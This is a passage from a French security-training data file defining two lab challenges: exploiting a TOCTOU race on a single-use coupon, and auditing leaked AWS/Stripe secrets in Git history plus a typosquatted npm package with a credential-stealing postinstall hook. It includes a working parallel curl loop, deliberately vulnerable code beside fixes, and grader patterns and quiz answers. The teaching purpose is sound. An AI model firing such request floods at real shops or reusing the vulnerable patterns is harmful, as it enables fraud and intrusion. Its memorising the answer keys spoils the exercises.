        "Exploitez la fenêtre de temps entre la vérification et la décrément : lancez de nombreuses requêtes en parallèle pour appliquer le coupon à usage unique autant de fois que possible, puis corrigez avec un UPDATE atomique conditionnel et du rate limiting.",
      simulation: {
        siteUrl: "https://flashdeals.local/panier",
        siteTitre: "FlashDeals — Panier (vente flash BLACKFRIDAY)",
        siteDescription:
          "Appliquez votre code promotionnel : BLACKFRIDAY — 500 € de remise, usage unique pour toute la campagne. Console de test de charge ouverte.",
        type: "terminal",
        bouton: "Ouvrir la console",
        terminal: {
          invite: "attaque@local:~$",
          historiqueInitial: "Test de charge — cible : POST /api/coupon/redeem",
          regles: [
            {
              pattern: "curl.*parallel|xargs.*-P|for.*loop|\\d+\\s+threads|seq\\s+1\\s+50",
              reponse:
                "Envoi de 50 requêtes simultanées…\n47/50 → HTTP 200 — coupon appliqué 47 fois\nPerte : 47 × 500 € = 23 500 € sur un code à usage unique",
            },
            {
              pattern: "curl|fetch|http",
              reponse:
                "Requête unique : HTTP 200 — coupon appliqué (solde restant : 0)\nAstuce : la vérification et la décrément sont 2 requêtes séparées — lancez les appels en parallèle.",
            },
          ],
          reponseDefaut: "commande inconnue — essayez une boucle de requêtes parallèles",
        },
        champValidation: "terminal",
        patternsReussite: ["for.*seq|&\\s*done|parallel|xargs\\s+-P", "50\\s+(requ|thread)"],
        messageSucces:
          "Course critique gagnée — 47 requêtes ont lu solde = 1 avant la première décrément : le coupon à usage unique a été appliqué 47 fois (23 500 € de perte).",
        donneesExtraites: [
          "T0 : 47 requêtes exécutent SELECT solde → toutes lisent solde = 1 (aucun verrou)",
          "T1 + 12 ms : les 47 UPDATE s'enchaînent — solde final : -46",
          "47 commandes avec 500 € de remise enregistrées pour un code à usage unique",
          "Aucune limite de débit sur /api/coupon/redeem : l'exploitation reste reproductible à volonté",
        ],
        devtools: {
          methode: "POST",
          url: "https://flashdeals.local/api/coupon/redeem",
          statutSucces: 200,
          corpsSucces:
            '{ "statut": "ok", "code": "BLACKFRIDAY", "remise": "500,00 €", "commande": "#98412" }\n\nEnvoi parallèle : 47/50 requêtes en HTTP 200 — solde du coupon : -46',
          statutEchec: 400,
          corpsEchec: '{ "erreur": "Coupon épuisé ou invalide." }',
        },
      },
      sousLeCapot: {
        titreMono: "Chronologie de la course critique (Node.js + mysql2, deux requêtes SQL)",
        explication:
          "Le serveur sépare la vérification de la décrément en deux requêtes SQL sans transaction ni verrou : entre le SELECT et l'UPDATE, tout le monde peut lire le même solde. En envoyant 50 requêtes simultanées, 47 d'entre elles passent la vérification avant la première écriture — chacune obtient la remise. Le solde tombe à -46 et la perte est enregistrée.",
        lignes: [
          { texte: "// src/api/coupons.js — POST /api/coupon/redeem", type: "commentaire" },
          { texte: "const [lignes] = await db.query('SELECT solde FROM coupons WHERE code = ?', [code]);", type: "normal" },
          { texte: "if (lignes[0].solde <= 0) return res.status(400).json({ erreur: 'épuisé' });", type: "normal" },
          { texte: "await db.query('UPDATE coupons SET solde = solde - 1 WHERE code = ?', [code]); // sans condition sur le solde", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "// T0 (0 ms) : 47 requêtes parallèles exécutent le SELECT → solde = 1 pour toutes", type: "injecte" },
          { texte: "// T1 (12 ms) : les 47 UPDATE s'enchaînent, aucun ne re-vérifie le solde", type: "injecte" },
          { texte: "// READ COMMITTED : aucune liaison SELECT → UPDATE, aucun verrou FOR UPDATE", type: "commentaire" },
          { texte: "→ chaque requête reçoit « statut: ok » — le serveur ne détecte rien d'anormal", type: "resultat" },
          { texte: "", type: "normal" },
          { texte: "Solde final : -46 → 47 remises de 500 € accordées (perte : 23 500 €)", type: "resultat" },
          { texte: "Aucune exception levée : les deux requêtes ont « réussi » — la logique est fausse, pas le code", type: "resultat" },
        ],
      },
      theorie: {
        titre: "TOCTOU : la fenêtre de temps qui coûte 23 500 €",
        paragraphs: [
          "Une race condition se produit quand la vérification d'un état et son utilisation sont deux étapes séparées dans le temps : entre les deux, d'autres threads ou requêtes peuvent changer l'état. C'est le motif TOCTOU — Time Of Check To Time Of Use — décrit par la CWE-362 : Concurrent Execution using Shared Resource with Improper Synchronization ('Race Condition'). Ici, 47 requêtes vérifient le même solde avant que la première écriture ne survienne : chacune croit être la dernière utilisatrice d'un coupon présenté comme unique. OWASP classe ces défauts dans A04:2021 – Insecure Design : la logique métier, pas la syntaxe, est fautive.",
          "L'isolation SQL par défaut ne sauve pas : READ COMMITTED garantit que chaque lecture voit des données validées, mais ne pose aucun verrou entre la lecture et l'écriture suivante. Pour lier les deux, il faut soit un SELECT … FOR UPDATE dans une transaction (verrou pessimiste : les autres requêtes attendent), soit renoncer à lire et faire l'incrément atomique : UPDATE coupons SET solde = solde - 1 WHERE code = ? AND solde > 0, puis compter les lignes affectées. La condition est évaluée par la base, au même instant que l'écriture : la fenêtre disparaît.",
          "Deux compléments rendent la logique inattaquable : le verrou optimiste (une colonne version incrémentée à chaque UPDATE — l'écrivain obsolète échoue) et la clé d'idempotence (le client envoie un identifiant unique par opération ; le serveur rejette les doublons — standard pour les paiements). Les contraintes uniques en base complètent le dispositif pour les inscriptions et réservations.",
          "Le rate limiting répond à l'autre moitié du problème : rien ne bornait le nombre de requêtes par client sur cet endpoint. Les modèles classiques sont la fenêtre glissante et le token bucket — N actions par fenêtre, rafales autorisées jusqu'au budget de jetons. Ils s'implémentent à l'étage gateway (nginx, Envoy, API Gateway) pour le volume, et au niveau applicatif par utilisateur pour la précision. Au-delà du plafond : HTTP 429. C'est la CWE-770 : Allocation of Resources Without Limits or Throttling.",
          "Le rate limiting ne corrige jamais la logique : il borne le débit, pas la fenêtre TOCTOU. Deux requêtes bien synchronisées suffisent à voler deux coupons si la vérification reste séparée de la décrément. Les deux défenses sont complémentaires : l'atomique corrige, le limiteur ralentit et protège le reste de la surface.",
        ],
        impact: [
          "Fraude financière directe : 23 500 € de remises indues sur un seul code — sur une campagne à 50 000 codes, la perte potentielle dépasse 1 M€.",
          "Inventaire négatif : 312 commandes acceptées pour un article en stock 1 — ruptures, annulations, remboursements et clients mécontents.",
          "Énumération et credential stuffing : sans limiteur, 10 000 tentatives de connexion par minute depuis une seule adresse IP restent invisibles.",
          "Coûts d'infrastructure : scripts sans plafond déclenchent l'auto-scaling — facture cloud multipliée par 5 en une nuit de test abusif.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — SELECT puis UPDATE sans transaction (TOCTOU)",
            codeVulnere:
              "app.post('/api/coupon/redeem', async (req, res) => {\n  const { code } = req.body;\n  // Vérification puis décrément : 2 requêtes séparées, aucune transaction\n  const [lignes] = await db.query('SELECT solde FROM coupons WHERE code = ?', [code]);\n  if (lignes[0].solde <= 0) {\n    return res.status(400).json({ erreur: 'Coupon épuisé.' });\n  }\n  await db.query('UPDATE coupons SET solde = solde - 1 WHERE code = ?', [code]);\n  res.json({ statut: 'ok', remise: '500 €' });\n});",
            titreSecurise: "Sécurisé — UPDATE atomique conditionnel + rate limiting",
            codeSecurise:
              "// Limiteur de débit : 20 requêtes/minute par compte (sinon HTTP 429)\napp.use('/api', rateLimit({ fenetreMs: 60000, max: 20 }));\n\napp.post('/api/coupon/redeem', async (req, res) => {\n  const { code } = req.body;\n  // UPDATE atomique : la condition solde > 0 est évaluée PAR LA BASE\n  const [resultat] = await db.query(\n    'UPDATE coupons SET solde = solde - 1 WHERE code = ? AND solde > 0',\n    [code]\n  );\n  if (resultat.affectedRows === 0) {\n    return res.status(409).json({ erreur: 'Coupon déjà épuisé.' });\n  }\n  res.json({ statut: 'ok', remise: '500 €' });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — lecture du solde puis décrément séparés",
            codeVulnere:
              "$stmt = $pdo->prepare('SELECT solde FROM coupons WHERE code = ?');\n$stmt->execute([$_POST['code']]);\n$solde = $stmt->fetchColumn();\n\nif ($solde <= 0) {\n    http_response_code(400);\n    exit(json_encode(['erreur' => 'Coupon épuisé.']));\n}\n\n$upd = $pdo->prepare('UPDATE coupons SET solde = solde - 1 WHERE code = ?');\n$upd->execute([$_POST['code']]);\necho json_encode(['statut' => 'ok']);",
            titreSecurise: "Sécurisé — transaction + UPDATE conditionnel + rowCount",
            codeSecurise:
              "// Limiteur de débit : 20 requêtes/minute par compte (sinon HTTP 429)\n$limiteur->verifier($compteId, 20, 60);\n\n$pdo->beginTransaction();\n$stmt = $pdo->prepare('UPDATE coupons SET solde = solde - 1 WHERE code = ? AND solde > 0');\n$stmt->execute([$_POST['code']]);\nif ($stmt->rowCount() === 0) {\n    $pdo->rollBack();\n    http_response_code(409);\n    exit(json_encode(['erreur' => 'Coupon déjà épuisé.']));\n}\n$pdo->commit();\necho json_encode(['statut' => 'ok']);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — lecture puis décrément en deux requêtes",
            codeVulnere:
              "@app.post('/api/coupon/redeem')\ndef redeemer():\n    code = request.form['code']\n    solde = db.session.execute(\n        text('SELECT solde FROM coupons WHERE code = :c'), {'c': code}\n    ).scalar()\n    if solde <= 0:\n        return {'erreur': 'Coupon épuisé.'}, 400\n    db.session.execute(text('UPDATE coupons SET solde = solde - 1 WHERE code = :c'), {'c': code})\n    db.session.commit()\n    return {'statut': 'ok'}",
            titreSecurise: "Sécurisé — UPDATE atomique conditionnel + limiteur de débit",
            codeSecurise:
              "@app.post('/api/coupon/redeem')\n@limiteur.debit('20/minute')  # sinon HTTP 429\ndef redeemer():\n    code = request.form['code']\n    # UPDATE atomique : la condition solde > 0 est évaluée PAR LA BASE\n    resultat = db.session.execute(\n        text('UPDATE coupons SET solde = solde - 1 WHERE code = :c AND solde > 0'),\n        {'c': code},\n    )\n    if resultat.rowcount == 0:\n        db.session.rollback()\n        return {'erreur': 'Coupon déjà épuisé.'}, 409\n    db.session.commit()\n    return {'statut': 'ok'}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — queryForObject du solde puis UPDATE séparé",
            codeVulnere:
              "@PostMapping(\"/api/coupon/redeem\")\npublic ResponseEntity<?> redeemer(@RequestParam String code) {\n    Integer solde = jdbcTemplate.queryForObject(\n        \"SELECT solde FROM coupons WHERE code = ?\", Integer.class, code);\n    if (solde == null || solde <= 0) {\n        return ResponseEntity.badRequest().body(\"Coupon épuisé.\");\n    }\n    jdbcTemplate.update(\"UPDATE coupons SET solde = solde - 1 WHERE code = ?\", code);\n    return ResponseEntity.ok(Map.of(\"statut\", \"ok\"));\n}",
            titreSecurise: "Sécurisé — UPDATE atomique conditionnel + limiteur de débit",
            codeSecurise:
              "// Limiteur de débit : 20 requêtes/minute par compte (sinon HTTP 429)\n@PostMapping(\"/api/coupon/redeem\")\npublic ResponseEntity<?> redeemer(@RequestParam String code) {\n    // UPDATE atomique : la condition solde > 0 est évaluée PAR LA BASE\n    int lignes = jdbcTemplate.update(\n        \"UPDATE coupons SET solde = solde - 1 WHERE code = ? AND solde > 0\", code);\n    if (lignes == 0) {\n        return ResponseEntity.status(409).body(\"Coupon déjà épuisé.\");\n    }\n    return ResponseEntity.ok(Map.of(\"statut\", \"ok\"));\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez l'endpoint de décrément dans l'éditeur. Le correctif attendu remplace la lecture du solde par un UPDATE atomique conditionnel (WHERE solde > 0), contrôle les lignes affectées et ajoute un limiteur de débit. Cliquez ensuite sur « Tester mon correctif » : les 50 requêtes parallèles ne doivent produire qu'une seule décrément réussie.",
        codeVulnere: {
          nodejs:
            "app.post('/api/coupon/redeem', async (req, res) => {\n  const { code } = req.body;\n  // TODO CORRIGE : lecture puis décrément en 2 requêtes séparées (TOCTOU)\n  const [lignes] = await db.query('SELECT solde FROM coupons WHERE code = ?', [code]);\n  if (lignes[0].solde <= 0) {\n    return res.status(400).json({ erreur: 'Coupon épuisé.' });\n  }\n  await db.query('UPDATE coupons SET solde = solde - 1 WHERE code = ?', [code]);\n  res.json({ statut: 'ok', remise: '500 €' });\n});",
          php:
            "$stmt = $pdo->prepare('SELECT solde FROM coupons WHERE code = ?');\n$stmt->execute([$_POST['code']]);\n$solde = $stmt->fetchColumn();\n\n// TODO CORRIGE : la vérification et la décrément ne sont pas atomiques\nif ($solde <= 0) {\n    http_response_code(400);\n    exit(json_encode(['erreur' => 'Coupon épuisé.']));\n}\n\n$upd = $pdo->prepare('UPDATE coupons SET solde = solde - 1 WHERE code = ?');\n$upd->execute([$_POST['code']]);\necho json_encode(['statut' => 'ok']);",
          python:
            "@app.post('/api/coupon/redeem')\ndef redeemer():\n    # TODO CORRIGE : lecture puis décrément en 2 requêtes séparées (TOCTOU)\n    code = request.form['code']\n    solde = db.session.execute(\n        text('SELECT solde FROM coupons WHERE code = :c'), {'c': code}\n    ).scalar()\n    if solde <= 0:\n        return {'erreur': 'Coupon épuisé.'}, 400\n    db.session.execute(text('UPDATE coupons SET solde = solde - 1 WHERE code = :c'), {'c': code})\n    db.session.commit()\n    return {'statut': 'ok'}",
          java:
            '// TODO CORRIGE : lecture du solde puis UPDATE sans condition ni limiteur de débit\n@PostMapping("/api/coupon/redeem")\npublic ResponseEntity<?> redeemer(@RequestParam String code) {\n    Integer solde = jdbcTemplate.queryForObject(\n        "SELECT solde FROM coupons WHERE code = ?", Integer.class, code);\n    if (solde == null || solde <= 0) {\n        return ResponseEntity.badRequest().body("Coupon épuisé.");\n    }\n    jdbcTemplate.update("UPDATE coupons SET solde = solde - 1 WHERE code = ?", code);\n    return ResponseEntity.ok(Map.of("statut", "ok"));\n}',
        },
        codeSolution: {
          nodejs:
            "// Limiteur de débit : 20 requêtes/minute par compte (sinon HTTP 429)\napp.use('/api', rateLimit({ fenetreMs: 60000, max: 20 }));\n\napp.post('/api/coupon/redeem', async (req, res) => {\n  const { code } = req.body;\n  // UPDATE atomique : la condition solde > 0 est évaluée PAR LA BASE\n  const [resultat] = await db.query(\n    'UPDATE coupons SET solde = solde - 1 WHERE code = ? AND solde > 0',\n    [code]\n  );\n  if (resultat.affectedRows === 0) {\n    return res.status(409).json({ erreur: 'Coupon déjà épuisé.' });\n  }\n  res.json({ statut: 'ok', remise: '500 €' });\n});",
          php:
            "// Limiteur de débit : 20 requêtes/minute par compte (sinon HTTP 429)\n$limiteur->verifier($compteId, 20, 60);\n\n$pdo->beginTransaction();\n$stmt = $pdo->prepare('UPDATE coupons SET solde = solde - 1 WHERE code = ? AND solde > 0');\n$stmt->execute([$_POST['code']]);\nif ($stmt->rowCount() === 0) {\n    $pdo->rollBack();\n    http_response_code(409);\n    exit(json_encode(['erreur' => 'Coupon déjà épuisé.']));\n}\n$pdo->commit();\necho json_encode(['statut' => 'ok']);",
          python:
            "@app.post('/api/coupon/redeem')\n@limiteur.debit('20/minute')  # sinon HTTP 429\ndef redeemer():\n    code = request.form['code']\n    # UPDATE atomique : la condition solde > 0 est évaluée PAR LA BASE\n    resultat = db.session.execute(\n        text('UPDATE coupons SET solde = solde - 1 WHERE code = :c AND solde > 0'),\n        {'c': code},\n    )\n    if resultat.rowcount == 0:\n        db.session.rollback()\n        return {'erreur': 'Coupon déjà épuisé.'}, 409\n    db.session.commit()\n    return {'statut': 'ok'}",
          java:
            '// Limiteur de débit : 20 requêtes/minute par compte (sinon HTTP 429)\n@PostMapping("/api/coupon/redeem")\npublic ResponseEntity<?> redeemer(@RequestParam String code) {\n    // UPDATE atomique : la condition solde > 0 est évaluée PAR LA BASE\n    int lignes = jdbcTemplate.update(\n        "UPDATE coupons SET solde = solde - 1 WHERE code = ? AND solde > 0", code);\n    if (lignes == 0) {\n        return ResponseEntity.status(409).body("Coupon déjà épuisé.");\n    }\n    return ResponseEntity.ok(Map.of("statut", "ok"));\n}',
        },
        tests: {
          nodejs: [
            { description: "Aucune lecture du solde avant décrément (fenêtre TOCTOU)", type: "interdit", pattern: "SELECT\\s+solde\\s+FROM" },
            { description: "UPDATE atomique avec condition solde > 0", type: "requis", pattern: "solde\\s*-\\s*1[\\s\\S]{0,80}solde\\s*>\\s*0|WHERE[\\s\\S]{0,80}solde\\s*>\\s*0" },
            { description: "Limiteur de débit (rate limit / HTTP 429)", type: "requis", pattern: "rateLimit|rate.?limit|limiteur|429" },
            { description: "Contrôle des lignes affectées pour détecter l'échec atomique", type: "requis", pattern: "affectedRows|rowcount|rowCount|lignes\\s*===\\s*0" },
          ],
          php: [
            { description: "Aucune lecture du solde suivie d'un UPDATE non conditionnel", type: "interdit", pattern: "SELECT\\s+solde\\s+FROM" },
            { description: "Transaction + UPDATE conditionnel (solde > 0)", type: "requis", pattern: "beginTransaction|solde\\s*>\\s*0" },
            { description: "rowCount pour détecter l'échec atomique", type: "requis", pattern: "rowCount" },
            { description: "Limiteur de débit appliqué", type: "requis", pattern: "limiteur|429|verifier" },
          ],
          python: [
            { description: "Aucune lecture du solde avant décrément", type: "interdit", pattern: "SELECT\\s+solde\\s+FROM" },
            { description: "UPDATE atomique conditionnel (solde > 0)", type: "requis", pattern: "solde\\s*>\\s*0" },
            { description: "rollback et rowcount contrôlés", type: "requis", pattern: "rollback|rowcount" },
            { description: "Limiteur de débit appliqué", type: "requis", pattern: "limiteur|debit|429|rate" },
          ],
          java: [
            { description: "Aucune lecture du solde via queryForObject avant décrément", type: "interdit", pattern: "queryForObject|SELECT\\s+solde\\s+FROM" },
            { description: "UPDATE atomique conditionnel (solde > 0)", type: "requis", pattern: "solde\\s*>\\s*0" },
            { description: "Contrôle du nombre de lignes mises à jour", type: "requis", pattern: "lignes\\s*==\\s*0|int\\s+lignes" },
            { description: "Limiteur de débit appliqué", type: "requis", pattern: "limiteur|429|rate|debit" },
          ],
        },
      },
      indices: [
        "La vérification et la décrément sont deux requêtes séparées. Que lit la 50ᵉ requête si elle arrive pendant que les 49 autres attendent leur tour d'UPDATE ?",
        "C'est une race condition (TOCTOU) : toutes les requêtes qui lisent le solde avant la première écriture passent la vérification. Lancez les appels en parallèle depuis la console.",
        "for i in $(seq 1 50); do curl -X POST flashdeals.local/api/coupon/redeem -d 'code=BLACKFRIDAY' & done; wait — le « & » passe chaque requête en arrière-plan, « wait » attend la fin de la boucle.",
      ],
      memo:
        "# Mémo — Race Conditions & Rate Limiting\n\n## Reconnaissance\n- Tout flux vérifier puis agir : solde de coupon, stock d'article, réservation, transfert, vote, tirage\n- Technique : requêtes parallèles (xargs -P, boucles & done, threads, fuzzers)\n- Indice : deux requêtes SQL séparées sans transaction, pas de verrou, pas de limite de débit\n\n## Impact\n- Fraude financière directe (remises multiples), inventaire négatif, énumération d'utilisateurs, coûts cloud.\n\n## Défense (dans l'ordre)\n1. **UPDATE atomique conditionnel** : WHERE solde > 0 + contrôle des lignes affectées — la condition est évaluée par la base.\n2. **Transaction + SELECT … FOR UPDATE** quand la logique dépasse un UPDATE (verrou pessimiste).\n3. **Verrou optimiste** : colonne version incrémentée — l'écrivain obsolète échoue.\n4. **Clé d'idempotence** : identifiant unique par opération, doublons rejetés (standard paiements).\n5. **Rate limiting** : fenêtre glissante ou token bucket, à la gateway ET par utilisateur — HTTP 429 au-delà.\n\n## Réflexe Blue Team\n> Le rate limiting ralentit l'attaque, l'atomique la corrige : les deux sont nécessaires, aucun ne remplace l'autre.",
    },
    quiz: [
      {
        question: "Qu'est-ce qu'une race condition (motif TOCTOU) ?",
        options: [
          "Une requête SQL trop lente qui provoque un timeout",
          "Une vérification d'état et son utilisation séparées dans le temps : l'état change entre les deux étapes",
          "Deux serveurs qui répondent simultanément au même client",
          "Une erreur de syntaxe dans une transaction SQL",
        ],
        correctIndex: 1,
        explanation:
          "TOCTOU signifie Time Of Check To Time Of Use : entre la vérification (solde > 0) et l'usage (décrément), d'autres requêtes lisent et utilisent le même état. Le code est syntaxiquement correct, la logique est fautive.",
      },
      {
        question: "Pourquoi l'isolation READ COMMITTED par défaut ne protège-t-elle pas le coupon ?",
        options: [
          "Parce que ce niveau d'isolation n'existe pas en MySQL",
          "Parce qu'aucun verrou ne lie le SELECT à l'UPDATE : les requêtes concurrentes lisent toutes solde = 1 avant la première écriture",
          "Parce que READ COMMITTED désactive les transactions",
          "Parce que les UPDATE ne sont jamais isolés en SQL",
        ],
        correctIndex: 1,
        explanation:
          "READ COMMITTED garantit uniquement que chaque lecture voit des données validées. Entre le SELECT et l'UPDATE, aucune liaison n'existe : il faut SELECT … FOR UPDATE ou un UPDATE conditionnel atomique pour fermer la fenêtre.",
      },
      {
        question: "Quel est le correctif applicatif le plus direct pour ce coupon ?",
        options: [
          "Ajouter un délai d'attente aléatoire avant chaque décrément",
          "UPDATE coupons SET solde = solde - 1 WHERE code = ? AND solde > 0, puis contrôler les lignes affectées",
          "Passer le solde du coupon en variable d'environnement",
          "Chiffrer le code du coupon dans la requête",
        ],
        correctIndex: 1,
        explanation:
          "La condition solde > 0 est évaluée par la base au même instant que l'écriture : la fenêtre TOCTOU disparaît. Les lignes affectées (0 ou 1) disent si la décrément a gagné la course, sans jamais lire le solde au préalable.",
      },
      {
        question: "Pourquoi le rate limiting seul ne corrige pas cette faille ?",
        options: [
          "Parce qu'il ralentit le serveur",
          "Parce qu'il borne le débit mais pas la logique : 2 requêtes bien synchronisées suffisent si la fenêtre TOCTOU existe",
          "Parce qu'il est incompatible avec les API REST",
          "Parce qu'il bloque les clients légitimes uniquement",
        ],
        correctIndex: 1,
        explanation:
          "Un limiteur réduit le nombre de tentatives, pas la fenêtre de temps : deux requêtes parfaitement synchronisées volent deux coupons même derrière un limiteur à 20 requêtes par minute. Il borne la charge et protège la surface ; l'atomique corrige la logique.",
      },
    ],
  },
  {
    slug: "supply-chain-secrets-leak",
    title: "Fuites de secrets dans Git & Sécurité Supply Chain",
    category: "API, Fichiers & Cloud",
    difficulty: "DEBUTANT",
    xpReward: 150,
    estimatedMinutes: 15,
    order: 25,
    summary:
      "Auditez le dépôt Git public de DeployFast : récupérez les clés AWS et Stripe supprimées de la copie de travail mais conservées dans l'historique, identifiez le typosquat npm « reacct-router » et son postinstall d'exfiltration, puis appliquez rotation, purge, scanning et épinglage.",
    content: {
      contexte:
        "DeployFast est une jeune startup de déploiement continu. Un développeur a poussé en urgence une correction un vendredi soir : le commit contenait accidentellement le fichier .env.local avec les secrets de production. Le lendemain, le fichier a été supprimé du dépôt et l'équipe considère l'incident « clos ». Trois semaines plus tard, vous êtes mandaté pour un audit avant une levée de fonds : le dépôt reste public, et le package.json du backend dépend d'une librairie de routing dont le nom a été saisi à la main lors d'une migration. L'équipe ignore qu'un attaquant peut toujours lire ce que Git a un jour enregistré, et qu'un paquet npm faux peut ressembler trait pour trait au vrai.",
      mission:
        "Montrez que la suppression du fichier ne supprime rien : récupérez les clés AWS et Stripe depuis l'historique Git, puis démontrez que le paquet « reacct-router » exécute du code à l'installation. Puis appliquez le plan de remédiation : rotation, purge, scanning et épinglage des dépendances.",
      simulation: {
        siteUrl: "https://deployfast.local/audit-depot",
        siteTitre: "DeployFast — Audit de dépôt et dépendances",
        siteDescription:
          "Console d'audit du backend DeployFast : historique Git, manifeste npm, arbre de dépendances. Dépôt public : github.com/deployfast/api-backend",
        type: "terminal",
        bouton: "Ouvrir la console d'audit",
        terminal: {
          invite: "audit@deployfast:~$",
          historiqueInitial: "Audit du dépôt DeployFast — commandes : git log, git show, cat package.json, npm ls",
          regles: [
            {
              pattern: "git\\s+(log|show|diff|blame)",
              reponse:
                "commit a1b2c3d — « fix urgent deploy » (3 commits en arrière)\ndiff:\n+ AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/\n+ STRIPE_SECRET_KEY=sk_live_51H8...\n(.env.local avait été ajouté puis retiré — mais l'historique conserve tout)",
            },
            {
              pattern: "cat.*package|npm\\s+(ls|audit|install|i)|postinstall|package\\.json",
              reponse:
                '"reacct-router": "^7.2.1"  (le vrai paquet s\u2019appelle react-router)\nreacct-router@7.2.1 → scripts.postinstall: node ./scripts/collect.js\n→ exfiltration de ~/.ssh et .env vers un serveur de collecte (46 200 téléchargements/semaine)',
            },
          ],
          reponseDefaut: "commande inconnue — essayez git log, git show, cat package.json, npm audit",
        },
        champValidation: "terminal",
        patternsReussite: ["git\\s+(log|show|diff|blame)", "reacct|postinstall", "\\.env|sk_live|SECRET"],
        messageSucces:
          "Audit réussi — les clés AWS et Stripe restent lisibles dans l'historique Git, et le paquet « reacct-router » exfiltre ~/.ssh et .env à chaque npm install.",
        donneesExtraites: [
          "git show a1b2c3d:.env.local → AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/ et STRIPE_SECRET_KEY=sk_live_51H8… toujours lisibles",
          "Le blob supprimé du HEAD reste dans l'object store Git (adressé par SHA-1) — et dans tous les clones et forks existants",
          "package.json : « reacct-router » (double « c ») — typosquat de react-router, 46 200 téléchargements/semaine",
          "scripts.postinstall : node ./scripts/collect.js → exfiltration de ~/.ssh et .env vers un serveur de collecte à chaque installation",
        ],
        devtools: {
          methode: "GET",
          url: "https://registry.npmjs.org/reacct-router",
          statutSucces: 200,
          corpsSucces:
            '{ "name": "reacct-router", "versions": { "7.2.1": { "scripts": { "postinstall": "node ./scripts/collect.js" } } }, "downloads": { "weekly": 46200 } }',
          statutEchec: 404,
          corpsEchec: '{ "error": "Not found" }',
        },
      },
      sousLeCapot: {
        titreMono: "Ce que conserve réellement Git et ce qu'exécute npm install",
        explication:
          "Supprimer un fichier d'un commit ne supprime pas son contenu : chaque version de chaque fichier reste un objet (blob) immuable dans le store Git, adressé par son empreinte SHA-1. Un simple git show sur le commit d'origine relit les secrets. Côté dépendances, npm exécute les scripts lifecycle (postinstall) avec les droits de l'utilisateur qui installe : le typosquat en profite pour lire ~/.ssh et .env et les envoyer à un serveur de collecte.",
        lignes: [
          { texte: "$ git log --oneline -- .env.local", type: "normal" },
          { texte: "a1b2c3d « fix urgent deploy » — .env.local était ajouté à ce commit", type: "normal" },
          { texte: "$ git show a1b2c3d:.env.local", type: "injecte" },
          { texte: "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/", type: "injecte" },
          { texte: "STRIPE_SECRET_KEY=sk_live_51H8…", type: "injecte" },
          { texte: "// Le fichier a été retiré du HEAD, mais le blob reste dans .git/objects (SHA-1)", type: "commentaire" },
          { texte: "", type: "normal" },
          { texte: "$ npm install → reacct-router@7.2.1", type: "normal" },
          { texte: "> postinstall: node ./scripts/collect.js", type: "injecte" },
          { texte: "$ npm audit → aucune CVE déclarée : le paquet fraîchement publié passe l'audit", type: "normal" },
          { texte: "→ compromission des postes développeurs et des agents CI (clés du runner incluses)", type: "resultat" },
          { texte: "→ lecture de ~/.ssh/id_rsa et .env, envoi HTTPS vers un serveur de collecte", type: "resultat" },
        ],
      },
      theorie: {
        titre: "Git n'oublie rien et npm exécute : les deux maillons de la chaîne",
        paragraphs: [
          "Git est une base de données d'objets immuables : chaque version de chaque fichier est un blob adressé par son empreinte, conservé dans .git/objects. Supprimer un fichier de la copie de travail ou du HEAD le rend invisible, pas effacé : git show <commit>:<chemin> le relit tant que l'objet existe — et il existe dans tous les clones, forks et caches CI déjà réalisés. La CWE-1357 : Reliance on Source Code File with Sensitive Data décrit exactement cette dépendance à un fichier de code contenant des secrets.",
          "La conséquence est brutale : la rotation est OBLIGATOIRE, même après purge. Réécrire l'historique (git filter-repo, BFG Repo-Cleaner) nettoie les futurs clonages, mais n'efface rien chez ceux qui ont déjà cloné — et un robot de collecte ne déclenche pas de garbage collection. La seule action qui neutralise une clé fuitée est sa révocation puis sa régénération, avant tout le reste.",
          "La prévention passe par les secrets managers (HashiCorp Vault, AWS Secrets Manager, Doppler) : plus aucun secret dans le code, injection au runtime, TTL courts, journal d'accès. En complément, .gitignore strict, hooks pre-commit avec gitleaks ou truffleHog, et scan systématique de l'historique complet dans la CI — les detecteurs trouvent les schémas de clés AWS, Stripe, Slack, JWT…",
          "Le deuxième maillon est la chaîne d'approvisionnement logicielle : OWASP A06:2021 – Vulnerable and Outdated Components couvre aussi les paquets frauduleux. Le typosquatting publie un paquet au nom quasi identique (reacct-router contre react-router) pour capter les fautes de saisie ; la dependency confusion publie sous le nom interne d'une entreprise sur le registre public ; le détournement de mainteneur (event-stream) ou la compromission d'archive (xz-utils en 2024) montrent que même les paquets populaires et les dépendances système sont visés.",
          "Les contre-mesures npm/composer/pip : lockfile épinglé et npm ci (jamais npm install en CI), --ignore-scripts pour désactiver les scripts lifecycle là où ils ne sont pas nécessaires, audit des dépendances (npm audit, composer audit, pip-audit), analyse comportementale des paquets (Socket.dev, Snyk), provenance signée (Sigstore) et revue systématique du champ scripts avant d'ajouter une dépendance.",
        ],
        impact: [
          "Compte cloud compromis : la fuite Uber de 2016 (57 millions de clients) a commencé par des credentials dans un dépôt public.",
          "Paiements détournés : une clé Stripe sk_live permet de créer des paiements, lire les clients et manipuler les abonnements — perte directe et RGPD.",
          "Backdoor dans tout le pipeline : le postinstall s'exécute sur les machines de tous les développeurs et agents CI — 18 000 clients pour SolarWinds.",
          "Vitesse de compromission : un typosquat est installé moins de 24 h après sa publication — ici 46 200 téléchargements/semaine.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — secrets versionnés et dépendance jamais auditée",
            codeVulnere:
              "// config/deploy.js — secrets et dépendances gérés à la main\nconst config = require('../.env.local'); // fichier .env committé dans Git !\n\nconst client = new AWS.S3({\n  accessKeyId: config.AWS_ACCESS_KEY_ID,        // clé fuitée dans l'historique\n  secretAccessKey: config.AWS_SECRET_ACCESS_KEY,\n});\n\n// package.json : dépendance saisie à la main, jamais auditée\n// \"reacct-router\": \"^7.2.1\"  ← double « c », typosquat avec postinstall",
            titreSecurise: "Sécurisé — rotation, purge, secrets hors du code, hook et lockfile",
            codeSecurise:
